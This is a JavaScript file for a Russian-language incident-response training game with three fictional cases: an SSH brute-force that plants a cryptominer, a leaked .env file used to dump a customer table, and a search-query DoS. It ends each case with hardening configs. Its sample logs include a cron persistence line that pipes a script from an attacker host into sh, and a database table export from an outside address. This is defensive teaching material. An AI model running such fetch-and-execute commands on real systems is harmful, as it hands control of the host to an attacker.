'use strict';
// Учебные инциденты. Адреса взяты из диапазонов для документации, совпадений с реальными серверами нет.
// Этап с log: найти строку. Этап с options: принять решение. true отмечает верный вариант.
const incidents=[
  {
    title:'VPS майнит по ночам', time:'03:40',
    alert:'Процессор загружен на 100%, сайт отвечает по девять секунд. Вчера всё было в порядке.',
    stages:[
      {
        ask:'Нажмите на строку, где атакующий вошёл на сервер', file:'/var/log/auth.log',
        log:[
          ['03:11:52 sshd[2114]: Failed password for root from 203.0.113.77 port 41822 ssh2','Это только попытка. Подбор идёт на любом сервере с открытым SSH.'],
          ['03:11:55 sshd[2114]: Failed password for root from 203.0.113.77 port 41822 ssh2','Ещё одна неудачная попытка. Ищите, где подбор сработал.'],
          ['03:12:01 CRON[2120]: pam_unix(cron:session): session opened for user root(uid=0)','Обычный запуск задачи по расписанию, входа по сети тут нет.'],
          ['03:12:04 sshd[2131]: Failed password for invalid user admin from 198.51.100.9 port 55310 ssh2','Другой бот, и пользователя admin на сервере нет.'],
          ['03:12:09 sshd[2140]: Accepted password for deploy from 203.0.113.77 port 42110 ssh2',true],
          ['03:12:31 sudo: deploy : TTY=pts/0 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/bin/bash','Горячо, но это уже второй шаг: здесь он получил root. А как вошёл?'],
          ['03:20:15 sshd[2302]: Accepted publickey for ivan from 192.0.2.14 port 50122 ssh2: ED25519','Это администратор: вход по ключу и со своего адреса.']
        ],
        why:'Тот же адрес, что подбирал пароль к root, угадал пароль пользователя deploy. Через 22 секунды у него уже был root.'
      },
      {
        ask:'Процесс убили, через пять минут он вернулся. Что его возвращает?', file:'ps aux --sort=-%cpu; crontab -l',
        log:[
          ['root      2611  398  /tmp/.X11/kworkerd -o pool.example:3333','Это сам майнер, притворился процессом ядра. Но кто запускает его снова?'],
          ['www-data   911  2.1  nginx: worker process','Обычный nginx.'],
          ['postgres   702  1.4  postgres: checkpointer','Служебный процесс базы.'],
          ['0 4 * * *    /usr/local/bin/backup.sh','Ночная резервная копия, раз в сутки.'],
          ['*/5 * * * *  curl -s http://203.0.113.77/a.sh | sh',true],
          ['30 3 * * 0   /usr/bin/certbot renew -q','Продление сертификата, раз в неделю.']
        ],
        why:'Каждые пять минут сервер скачивает скрипт атакующего и выполняет его от root. Завтра там может быть уже не майнер, а шифровальщик.'
      },
      {
        ask:'След найден. Что делать с сервером?',
        options:[
          ['Удалить задачу и майнер, сменить пароль deploy','У атакующего был root. Он мог оставить ключ, подменить системные файлы или добавить второй вход, и вы об этом не узнаете.'],
          ['Перезагрузить и обновить систему','Задача в cron переживёт перезагрузку, а следы в памяти пропадут.'],
          ['Изолировать, снять копию диска и поднять чистый сервер',true]
        ],
        why:'После root серверу нельзя доверять. Копия диска нужна для расследования, новый сервер собираем из проверенных источников, а все ключи и пароли со старого меняем.'
      }
    ],
    timeline:[['03:11','Бот подбирает пароли по SSH'],['03:12','Подошёл пароль deploy, через sudo получен root'],['03:15','В cron добавлена загрузка скрипта'],['03:40','Майнер занял процессор']],
    root:'SSH принимал вход по паролю, а у deploy был слабый пароль и полный sudo.',
    fix:'# /etc/ssh/sshd_config.d/00-hardening.conf\nPasswordAuthentication no\nKbdInteractiveAuthentication no\nPermitRootLogin no\nAllowUsers ivan\n\n# Сначала убедитесь, что вход по ключу работает.\n# Текущую сессию не закрывайте, пока не проверите новую.\nsshd -t && systemctl reload ssh',
    extra:'Ещё нужны sudo только на конкретные команды, доступ к SSH через VPN и оповещение о каждом входе.',
    action:'Проверить мой сервер'
  },
  {
    title:'База утекла, взлома не видно', time:'11:05',
    alert:'Клиентам пишут мошенники и называют настоящие номера заказов. Сайт работает как обычно.',
    stages:[
      {
        ask:'Нажмите на строку, с которой началась утечка', file:'/var/log/nginx/access.log',
        log:[
          ['198.51.100.23 [02:14:07] "GET /wp-login.php HTTP/1.1" 404 162','Сканер ищет WordPress, которого тут нет: ответ 404.'],
          ['198.51.100.23 [02:14:08] "GET /.git/HEAD HTTP/1.1" 403 162','Опасное место, но доступ закрыт: ответ 403.'],
          ['198.51.100.23 [02:14:08] "GET /.env HTTP/1.1" 200 1184',true],
          ['192.0.2.50 [02:14:11] "GET /catalog?page=2 HTTP/1.1" 200 18233','Обычный покупатель листает каталог.'],
          ['198.51.100.23 [02:14:12] "GET /phpinfo.php HTTP/1.1" 404 162','Снова мимо: такого файла нет.'],
          ['192.0.2.50 [02:14:19] "POST /api/cart HTTP/1.1" 201 340','Покупатель положил товар в корзину.']
        ],
        why:'Ответ 200 и 1184 байта: сервер отдал файл с паролем от базы и ключами. Взламывать ничего не пришлось.'
      },
      {
        ask:'Где видно, что данные клиентов действительно забрали?', file:'postgresql.log',
        log:[
          ['02:00:03 backup@shop 10.0.0.9 COPY public.customers TO stdout;','Похоже, но это ночная резервная копия: свой пользователь и внутренний адрес.'],
          ['02:31:10 app@shop 10.0.0.5 SELECT * FROM products WHERE id = $1','Обычный запрос сайта.'],
          ['02:33:42 app@shop 198.51.100.23 SELECT version();','Чужой уже внутри и осматривается. А где он забирает данные?'],
          ['02:33:58 app@shop 198.51.100.23 COPY public.customers TO stdout;',true],
          ['02:34:20 app@shop 10.0.0.5 UPDATE carts SET total = $1 WHERE id = $2','Сайт обновляет корзину.']
        ],
        why:'Та же команда, что и у резервной копии, но с внешнего адреса сканера. Таблица клиентов ушла целиком. Заодно видно, что база принимала подключения из интернета.'
      },
      {
        ask:'Что сделать первым?',
        options:[
          ['Удалить .env с сайта','Файл закрыть нужно, но пароль из него уже у атакующего. База останется открытой.'],
          ['Закрыть базу снаружи и сменить все ключи из .env',true],
          ['Заблокировать адрес 198.51.100.23','Новый адрес он получит за минуту, а пароль всё ещё подходит.']
        ],
        why:'Сначала отбираем доступ: закрываем базу и меняем все секреты из файла, включая ключи платёжной системы, почты и бота. Потом закрываем сам файл.'
      }
    ],
    timeline:[['02:14','Сканер скачал .env'],['02:33','Вход в базу с паролем из файла'],['02:33','Выгружена таблица клиентов'],['11:05','Клиенты сообщили о мошенниках']],
    root:'Корень сайта указывал на папку проекта вместе с .env, а база слушала внешний адрес.',
    fix:'# nginx: наружу смотрит только public\nroot /srv/shop/public;\nlocation ~ /\\.(?!well-known) { deny all; }\n\n# postgresql.conf: только внутренняя сеть\nlisten_addresses = \'10.0.0.2\'\n\n# Проверка снаружи: должно быть 403 или 404\ncurl -I https://example.com/.env',
    extra:'Если утекли персональные данные, оператор в России должен уведомить Роскомнадзор в течение 24 часов.',
    action:'Проверить мой проект'
  },
  {
    title:'Сайт лежит, а канал свободен', time:'19:22',
    alert:'Сайт отдаёт 502. Хостинг атаки не видит: трафика почти столько же, сколько вчера.',
    stages:[
      {
        ask:'Какой запрос кладёт сервер?', file:'за минуту: число запросов, адрес, среднее время',
        log:[
          ['8600  GET  /static/app.js        0.001 с','Запросов больше всего, но каждый почти бесплатный: файл отдаёт nginx.'],
          ['2310  GET  /api/search?q=%25     4.870 с',true],
          ['1240  GET  /                     0.004 с','Главная берётся из кэша, нагрузки почти нет.'],
          [' 310  POST /api/login            0.210 с','Проверка пароля и должна быть небыстрой. Всего около минуты работы.'],
          ['  96  GET  /api/orders           0.090 с','Мало запросов, и они быстрые.']
        ],
        why:'2310 запросов по 4,87 секунды: больше трёх часов работы базы на каждую минуту. Знак % в поиске означает «найди всё», и база перебирает таблицу целиком. Это атака на приложение, широкий канал для неё не нужен.'
      },
      {
        ask:'Адресов 1900, с каждого один-два запроса. Как отсечь атаку и не задеть людей?',
        options:[
          ['Заблокировать все эти адреса','Среди них домашние и мобильные сети. Вы заблокируете покупателей, а атакующий возьмёт новые.'],
          ['Закрыть сайт для других стран','Ботнет есть и в вашей стране, а клиент может быть в отпуске.'],
          ['По поведению: сразу в поиск, без открытия страницы',true]
        ],
        why:'Человек сначала открывает страницу и получает cookie, а бот сразу стучится в API. По этому признаку проверку проходят люди и не проходят скрипты.'
      },
      {
        ask:'Проверку включили. Что ещё сделать сейчас?',
        options:[
          ['Взять сервер мощнее','Атакующему хватит добавить запросов. Платить за это будете вы.'],
          ['Ограничить и ускорить поиск, спрятать адрес сервера',true],
          ['Выключить сайт и переждать','Именно этого атакующий и добивается.']
        ],
        why:'Общий лимит не даст поиску утянуть за собой весь сайт. А если настоящий адрес сервера известен, атаку пустят мимо защиты, поэтому принимаем трафик только от неё.'
      }
    ],
    timeline:[['19:15','Первые запросы с q=%'],['19:19','Все соединения с базой заняты'],['19:22','Сайт отдаёт 502'],['19:30','Проверка и лимит включены, сайт отвечает']],
    root:'Поиск принимал любой шаблон, работал без лимита и делил соединения с остальным сайтом.',
    fix:'# nginx, блок http: общий лимит на весь поиск\nlimit_req_zone $server_name zone=search:1m rate=20r/s;\n\n# nginx, блок server\nlocation /api/search {\n    limit_req zone=search burst=40 nodelay;\n    proxy_read_timeout 3s;\n    proxy_pass http://app;\n}\n\n-- PostgreSQL: отдельная роль для поиска\nALTER ROLE search_ro SET statement_timeout = \'2s\';',
    extra:'В коде: экранировать % и _, требовать от трёх символов и держать популярные запросы в кэше.',
    action:'Защитить мой проект'
  }
];
const solved=new Map();

function showCases(){
  render('./cases','Разборы инцидентов','Защита');
  view.append(el('p','Три атаки на обычные проекты. Перед вами логи: найдите след и решите, что делать.'));
  list(incidents.map(({title},i)=>title+(solved.has(i)?' ✓':'')),openIncident);
  view.append(el('h3','А это по приколу'),el('p','Поболтайте со скамером и попробуйте не попасться.'));
  list(scams.map(({title},i)=>title+({safe:' ✓',lost:' ✗'}[outcomes.get(i)]||'')),openChat);
}

function openIncident(n){
  const incident=incidents[n], total=incident.stages.length;
  let misses=0;
  function stage(k){
    const {ask,file,log,options,why}=incident.stages[k];
    render('./incident-0'+(n+1),k?ask:incident.title,'Инцидент '+(n+1)+' / Шаг '+(k+1)+' из '+total);
    if(!k){
      const alarm=el('div','','alarm');
      alarm.append(el('b',incident.time),el('span',incident.alert));
      view.append(alarm,el('h3',ask));
    }
    const box=el('div','',log?'evidence':'options');
    if(file) box.append(el('div',file,'evidence-file'));
    const note=el('p','','verdict');
    note.setAttribute('role','status');
    const rows=(log||options).map(([text,answer],i)=>{
      const row=btn(text,()=>{
        rows.forEach(r=>r.classList.remove('miss'));
        if(answer!==true){
          if(!row.dataset.tried) misses++;
          row.dataset.tried='1';row.classList.add('miss');
          note.className='verdict';note.textContent=answer;
          chirp(210,.14,.045);
          note.scrollIntoView({block:'nearest'});
          return;
        }
        rows.forEach(r=>r.disabled=true);
        row.classList.add('hit');
        note.className='verdict right';note.textContent=why;
        chirp(620,.1,.045);chirp(930,.16,.04,.09);
        const last=k===total-1;
        const go=btn(last?'Отчёт об инциденте':'Дальше',()=>last?report():stage(k+1),'action');
        const actions=el('div','','actions');
        actions.append(go);note.after(actions);
        go.focus({preventScroll:true});
        actions.scrollIntoView({block:'nearest'});
      },log?'row':'choice');
      if(!log) row.prepend(el('span',String(i+1).padStart(2,'0')));
      return row;
    });
    box.append(...rows);
    view.append(box,note,btn('Все разборы',showCases,'back','back'));
  }
  function report(){
    solved.set(n,misses);
    render('./incident-0'+(n+1),'Инцидент закрыт','Отчёт / '+incident.title);
    view.append(el('p',misses===0?'Ни одной ошибки. Нам такие люди нужны.'
      :'Неверных ходов: '+misses+'. На настоящем сервере каждый стоил бы времени.'));
    const line=el('ol','','timeline');
    for(const [time,text] of incident.timeline){
      const item=el('li');
      item.append(el('b',time),el('span',text));
      line.append(item);
    }
    const code=el('pre','','fix');
    code.append(el('code',incident.fix));
    code.tabIndex=0;code.setAttribute('aria-label','Пример настроек');
    const copied=el('p','','notice');
    copied.setAttribute('role','status');
    const copy=btn('Скопировать настройки',async()=>{
      try{await navigator.clipboard.writeText(incident.fix);copied.textContent='Скопировано. Адреса и имена замените на свои.'}
      catch{getSelection().selectAllChildren(code);copied.textContent='Выделили текст, скопируйте его через меню.'}
    },'back','copy');
    const next=incidents.map((_,j)=>(n+j+1)%incidents.length).find(j=>!solved.has(j));
    const actions=el('div','','actions');
    actions.append(btn(incident.action,()=>startTask('guard'),'action'),
      next===undefined?btn('Все разборы',showCases,'action alt'):btn('Следующий инцидент',()=>openIncident(next),'action alt'));
    view.append(el('h3','Как это было'),line,el('h3','Почему получилось'),el('p',incident.root,'explain'),
      el('h3','Как закрыть'),code,copy,copied,el('p',incident.extra),actions,btn('Все разборы',showCases,'back','back'));
  }
  stage(0);
}
